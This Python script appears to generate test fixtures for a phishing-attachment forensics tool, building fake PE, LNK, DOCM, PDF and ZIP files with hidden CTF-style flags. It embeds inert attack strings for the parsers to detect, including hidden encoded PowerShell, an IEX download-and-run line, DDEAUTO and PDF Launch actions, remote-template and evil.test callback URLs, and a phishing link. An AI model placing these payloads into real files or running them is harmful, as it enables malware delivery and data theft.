"""Build realistic binary fixtures so the attachment parsers are exercised
against real structures rather than mocks.

Run:  python tests/make_fixtures.py
"""
import os
import struct
import sys
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from phishforensics.util import enable_utf8_console
enable_utf8_console()

OUT = Path(__file__).resolve().parent / "fixtures"
OUT.mkdir(exist_ok=True)

# A fixed timestamp for every ZIP entry. Passing a bare name to ``writestr``
# makes zipfile stamp date_time from time.localtime(), so the same fixture gets
# different bytes on every run. That is invisible until something embeds one in
# a committed .eml and the sample no longer matches its own hash.
_ZIP_EPOCH = (2026, 1, 14, 3, 22, 10)


def zinfo(name: str) -> zipfile.ZipInfo:
    """A ZipInfo with a fixed timestamp, deflate, and a pinned host system.

    create_system is normally derived from sys.platform, which would make the
    fixtures differ between Windows and Linux checkouts. 0 is the MS-DOS value
    every real ZIP tool writes.
    """
    zi = zipfile.ZipInfo(name, date_time=_ZIP_EPOCH)
    zi.compress_type = zipfile.ZIP_DEFLATED
    zi.create_system = 0
    zi.external_attr = 0o600 << 16
    return zi


def write(name: str, data: bytes) -> None:
    (OUT / name).write_bytes(data)
    print(f"  wrote {name} ({len(data)} bytes)")


# ---------------------------------------------------------------- PE --------
def make_pe(extra_tail: bytes = b"", strings: list[str] | None = None) -> bytes:
    """A minimal but structurally valid 32-bit PE with one code section."""
    strings = strings or [
        "This program cannot be run in DOS mode.",
        "kernel32.dll", "VirtualAlloc", "WinExec",
        "powershell -nop -w hidden -enc SQBFAFgA",
        "Invoke-Expression",
        "http://evil.test/stage2.bin",
    ]

    # --- DOS header + stub -------------------------------------------------
    e_lfanew = 0x80
    dos = bytearray(b"\x00" * e_lfanew)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, e_lfanew)
    stub = bytes(strings[0], "ascii")[: e_lfanew - 0x40]
    dos[0x40:e_lfanew] = stub.ljust(e_lfanew - 0x40, b"\x00")

    # --- COFF header -------------------------------------------------------
    coff = struct.pack("<HHIIIHH",
                       0x014C,          # Machine: i386
                       1,               # NumberOfSections
                       0x5F000000,      # TimeDateStamp
                       0, 0,            # PointerToSymbolTable, NumberOfSymbols
                       0xE0,            # SizeOfOptionalHeader (PE32 = 224)
                       0x0102)          # Characteristics: EXECUTABLE_IMAGE | 32BIT

    # --- Optional header (PE32, 96 bytes of fixed fields) ------------------
    opt = struct.pack(
        "<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
        0x010B,        # Magic PE32
        14, 0,         # linker version
        0x200,         # SizeOfCode
        0,             # SizeOfInitializedData
        0,             # SizeOfUninitializedData
        0x1000,        # AddressOfEntryPoint
        0x1000,        # BaseOfCode
        0x1000,        # BaseOfData
        0x400000,      # ImageBase
        0x1000,        # SectionAlignment
        0x200,         # FileAlignment
        4, 0,          # OS version
        0, 0,          # Image version
        4, 0,          # Subsystem version
        0,             # Win32VersionValue
        0x2000,        # SizeOfImage
        0x400,         # SizeOfHeaders
        0,             # CheckSum
        2,             # Subsystem: GUI
        0x0040,        # DllCharacteristics: DYNAMIC_BASE
        0x100000, 0x1000,   # stack reserve / commit
        0x100000, 0x1000,   # heap reserve / commit
        0,             # LoaderFlags
        16)            # NumberOfRvaAndSizes
    assert len(opt) == 96, len(opt)

    # --- Data directories: index 1 is the import table --------------------
    import_rva, import_size = 0x1000, 0x40
    data_dirs = b""
    for index in range(16):
        if index == 1:
            data_dirs += struct.pack("<II", import_rva, import_size)
        else:
            data_dirs += struct.pack("<II", 0, 0)

    # --- Section table -----------------------------------------------------
    raw_offset = 0x400
    section = struct.pack("<8sIIII", b".text", 0x200, 0x1000, 0x200, raw_offset)
    section += struct.pack("<IIHHI", 0, 0, 0, 0, 0x60000020)  # CODE|EXEC|READ

    headers = bytes(dos) + b"PE\x00\x00" + coff + opt + data_dirs + section
    image = bytearray(headers)
    image += b"\x00" * (raw_offset - len(image))       # pad to the raw pointer
    body = b"".join(s.encode("ascii") + b"\x00" for s in strings[1:])
    image += body[:0x200].ljust(0x200, b"\x90")
    return bytes(image) + extra_tail


# ---------------------------------------------------------------- LNK -------
def make_lnk(target: str, arguments: str, name: str = "Invoice") -> bytes:
    """Shell Link v1: Header(0x4C) + LinkTargetIDList + LinkInfo + StringData.

    Field offsets follow MS-SHLLINK 2.3, which is what the analyser reads:
      0x00 HeaderSize  0x04 LinkCLSID  0x14 LinkFlags  0x18 FileAttributes
      0x1C CreationTime 0x24 AccessTime 0x2C FileSize   0x30 IconIndex
      0x34 ShowCommand 0x38 HotKey
    """
    HEADER_SIZE = 0x4C
    flags = 0x01 | 0x02 | 0x04 | 0x08 | 0x20      # targetid|linkinfo|name|relpath|args

    header = bytearray(HEADER_SIZE)
    struct.pack_into("<I", header, 0x00, HEADER_SIZE)
    struct.pack_into("<I", header, 0x14, flags)
    struct.pack_into("<I", header, 0x18, 0x20)          # FileAttributes: ARCHIVE
    struct.pack_into("<Q", header, 0x1C, 0)              # CreationTime: unset
    struct.pack_into("<Q", header, 0x24, 0)              # AccessTime: unset
    struct.pack_into("<I", header, 0x2C, 0)              # FileSize
    struct.pack_into("<I", header, 0x30, 0)              # IconIndex
    struct.pack_into("<I", header, 0x34, 1)              # ShowCommand: SW_SHOWNORMAL
    struct.pack_into("<I", header, 0x38, 0)              # HotKey
    # LinkCLSID at 0x04 stays all zeros: not a Windows-shell shortcut.

    idlist = b"\x00\x00" + b"\x00" * 18                  # minimal LinkTargetIDList

    target_u = target.encode("utf-16-le")
    link_info_header = 0x1C
    link_info_size = link_info_header + 4 + len(target_u) + 2
    link_info = struct.pack("<IIIIIII",
                            link_info_size,   # LinkInfoSize
                            link_info_header,  # LinkInfoHeaderSize
                            0,                # LinkInfoFlags
                            0,                # VolumeIDOffset
                            0,                # LocalBasePathOffset
                            0,                # CommonNetworkRelativeLinkOffset
                            link_info_header)  # CommonPathSuffixOffset
    link_info += struct.pack("<I", len(target_u)) + target_u + b"\x00\x00"
    assert len(link_info) == link_info_size, (len(link_info), link_info_size)

    name = name
    rel = target
    arg = arguments
    blob = bytes(header)
    blob += struct.pack("<H", len(idlist)) + idlist
    blob += link_info
    # StringData: CountCharacters is a CHARACTER count, then that many UTF-16
    # code units (MS-SHLLINK 2.3.2.2), so encode after measuring.
    blob += struct.pack("<H", len(name)) + name.encode("utf-16-le")
    blob += struct.pack("<H", len(rel)) + rel.encode("utf-16-le")
    blob += struct.pack("<H", len(arg)) + arg.encode("utf-16-le")
    return blob


# ------------------------------------------------------------- images -------
def make_images() -> None:
    from PIL import Image
    import io

    buf = io.BytesIO()
    Image.new("RGB", (32, 32), (200, 30, 30)).save(buf, "JPEG", quality=80)
    jpeg = buf.getvalue()

    # Add an EXIF block by hand (Pillow's writer needs piexif for writing).
    exif_payload = (
        b"Exif\x00\x00"
        + b"MM\x00\x2a" + struct.pack(">I", 8)
        + struct.pack(">H", 3)
        + b"\x01\x0f" + struct.pack(">II", 0x010f, 4) + b"\x00\x00\x00\x00"
        + b"\x87\x1a" + struct.pack(">II", 0x011a, 40)
        + b"C:\\Users\\admin\\Pictures\\capture.jpg\x00"
        + b"\x00\x00"
    )
    # Insert APP1 right after SOI.
    app1 = b"\xff\xe1" + struct.pack(">H", len(exif_payload) + 2) + exif_payload
    jpeg_with_exif = jpeg[:2] + app1 + jpeg[2:]
    write("photo_with_appended_flag.jpg",
          jpeg_with_exif + b"\r\nNOTE: flag{DELTARUNNER_jpeg_appended_9f3a}\r\n")

    buf = io.BytesIO()
    Image.new("RGB", (16, 16), (0, 128, 255)).save(buf, "PNG")
    png = buf.getvalue()
    write("stego.png",
          png + b"\x78\x9c" + bytes(range(256)) + b"\x00\x00\x00\x00"
          + b"flag{SPECTER_png_iend_payload_7b1c}")


# ---------------------------------------------------------------- docm ------
def make_docm() -> bytes:
    import io
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(zinfo("[Content_Types].xml"),
                    '<?xml version="1.0"?>'
                    '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                    '<Default Extension="xml" ContentType="application/xml"/>'
                    '<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>'
                    '</Types>')
        zf.writestr(zinfo("word/document.xml"), """<?xml version="1.0"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
 xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"
 xmlns:o="urn:schemas-microsoft-com:office:office">
<w:body>
<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>
<w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc.exe" </w:instrText></w:r>
<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>
<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>hidden marker flag{DOCM_VANISH_42}</w:t></w:r></w:p>
<w:p><w:r><w:object><o:OLEObject ProgID="Package" ShapeID="x"/></w:object></w:r></w:p>
</w:body></w:document>""")
        zf.writestr(zinfo("word/settings.xml"),
                    '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
                    ' xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
                    '<w:attachedTemplate r:id="rId7"/></w:settings>')
        zf.writestr(zinfo("word/_rels/settings.xml.rels"),
                    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                    '<Relationship Id="rId7" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"'
                    ' Target="https://attacker.test/template.dotm" TargetMode="External"/>'
                    '</Relationships>')
        zf.writestr(zinfo("word/vbaProject.bin"), bytes(range(256)) * 4)
        zf.writestr(zinfo("word/embeddings/oleObject1.bin"), bytes(range(128)))
        zf.writestr(zinfo("docProps/core.xml"),
                    '<?xml version="1.0"?><cp:coreProperties '
                    'xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"'
                    ' xmlns:dc="http://purl.org/dc/elements/1.1/">'
                    '<dc:creator>H\x00R Admin</dc:creator>'
                    '<cp:lastModifiedBy>HR Admin</cp:lastModifiedBy>'
                    '<dcterms:created>2026-01-02T03:04:05Z</dcterms:created>'
                    '</cp:coreProperties>')
    return buf.getvalue()


# ----------------------------------------------------------------- pdf ------
def make_pdf() -> bytes:
    objs = []
    objs.append(b"1 0 obj<</Type/Catalog/Pages 2 0 R/Names<</JavaScript 6 0 R>>>>endobj\nendobj\n")
    objs.append(b"2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\nendobj\n")
    objs.append(b"3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]/OpenAction<</S/JavaScript/JS(app.alert('pwned'))>>>>endobj\nendobj\n")
    objs.append(b"4 0 obj<</Producer(malicious-pdf-builder)/Author(IT-Admin)/Title(flag{PDF_META_TITLE_b21c})/CreationDate(D:20260102030405Z)>>endobj\nendobj\n")
    objs.append(b"5 0 obj<</Type/Action/S/Launch/F(cmd.exe /c calc.exe)>>endobj\nendobj\n")
    objs.append(b"6 0 obj<</JavaScript 7 0 R>>endobj\nendobj\n")
    objs.append(b"7 0 obj<</S/JavaScript/JS(this.exportDataObject({cName:'c1',dataElement:'d',r:new URL('http://evil.test/collect')}))>>endobj\nendobj\n")

    pdf = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for obj in objs:
        offsets.append(len(pdf))
        pdf += obj
    xref_at = len(pdf)
    pdf += b"xref\n0 %d\n" % (len(objs) + 1)
    pdf += b"0000000000 65535 f \n"
    for off in offsets:
        pdf += b"%010d 00000 n \n" % off
    pdf += b"trailer<</Size %d/Root 1 0 R/Info 4 0 R>>\nstartxref\n%d\n%%%%EOF\n" % (
        len(objs) + 1, xref_at)
    pdf += b"\n% hidden payload: flag{PDF_APPENDED_AFTER_EOF_551a}\n"
    return bytes(pdf)


# ----------------------------------------------------------------- zip ------
def make_zip_with_exe() -> bytes:
    """Mixed archive: one dangerous entry plus an innocuous readme."""
    import io
    exe = make_pe(strings=["MZ fake", "kernel32.dll", "powershell -enc QUJD"])
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(zinfo("setup.exe"), exe)
        zf.writestr(zinfo("readme.txt"), "flag{ZIP_NESTED_EXE_88d1}\n" + "A"*50)
    return buf.getvalue()


def make_wrapper_zip() -> bytes:
    """Every entry is dangerous: the archive is a bare payload wrapper."""
    import io
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(zinfo("setup.exe"), make_pe(strings=["MZ fake", "kernel32.dll"]))
        zf.writestr(zinfo("run.bat"), "@echo off\r\nstart setup.exe\r\n")
    return buf.getvalue()


def main() -> None:
    print(f"writing fixtures to {OUT}")
    write("invoice.docx.exe", make_pe(
        extra_tail=b"\x00" * 16 + b"config=host=evil.test;port=4444;flag{PE_OVERLAY_c3f1}",
        strings=["This program cannot be run in DOS mode.", "kernel32.dll",
                 "CreateProcessA", "powershell -nop -w hidden -enc SQBFAFgA",
                 "FromBase64String", "IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a')"]))
    write("photo_with_appended_flag.jpg", b"")
    make_images()
    write("invoice.docm", make_docm())
    write("report.pdf", make_pdf())
    write("OpenInvoice.lnk", make_lnk(
        target=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        arguments="-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"))
    write("OpenInvoice.url",
          b"[InternetShortcut]\r\nURL=https://paypal-secure-verification.test/login\r\n"
          b"IconFile=C:\\Windows\\System32\\calc.exe\r\nIconIndex=0\r\n")
    write("notes.txt", "Project Falcon review.\n".encode()
          + "Phase 2 key: fl".encode() + b"\xe2\x80\x8b" + "ag{ZERO_WIDTH_in_txt_1a2b}".encode()
          + b"\nDone.\n")
    write("payload.zip", make_zip_with_exe())
    write("wrapper.zip", make_wrapper_zip())
    write("quarterly.xlsx.exe", make_pe(strings=["MZ", "kernel32.dll", "cmd.exe /c whoami"]))
    print("done")


if __name__ == "__main__":
    main()